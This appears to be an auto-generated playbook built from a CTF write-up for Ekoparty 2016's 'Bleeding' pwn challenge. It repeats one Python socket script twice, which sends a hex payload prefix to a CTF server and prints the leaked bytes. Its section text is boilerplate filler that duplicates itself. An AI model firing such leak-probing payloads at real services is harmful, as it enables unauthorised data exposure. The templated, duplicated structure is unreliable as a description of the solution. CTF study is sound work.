# Bleeding (pwn 50)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C68C0E8876EB0DE`
> Repository: p4-team/ctf
> Original path: 2016-10-26-ekoparty/pwn_50/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-10-26-ekoparty/pwn_50/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** 2016 10 26 Ekoparty
**Difficulty:** 

## Description

Public 2016 10 26 ekoparty write-up for Bleeding (pwn 50).

## Concept

Public 2016 10 26 ekoparty write-up for Bleeding (pwn 50).

## Objective

Reproduce the documented solution for Bleeding (pwn 50) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import socket
from time import sleep

def encode():
    # full payload: 'ef9e8dd834ffbabea6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b2860a00'
	# only prefix
    return 'ef9e8dd834ffbabea6d5'.decode('hex')

def main():
    url = "4ff0eff1d46c1d74d152aaf36de6f2799020bdbc.ctf.site"
    port = 50000
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((url, port))
    sleep(1)
    s.sendall(encode())
    sleep(1)
    received = s.recv(9999)
    print(received)
    print(received.encode("hex"))

main()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import socket
from time import sleep

def encode():
    # full payload: 'ef9e8dd834ffbabea6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b286c2c6a6d5c697b2860a00'
	# only prefix
    return 'ef9e8dd834ffbabea6d5'.decode('hex')

def main():
    url = "4ff0eff1d46c1d74d152aaf36de6f2799020bdbc.ctf.site"
    port = 50000
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((url, port))
    sleep(1)
    s.sendall(encode())
    sleep(1)
    received = s.recv(9999)
    print(received)
    print(received.encode("hex"))

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-10-26-ekoparty/pwn_50/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-10-26-ekoparty/pwn_50/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
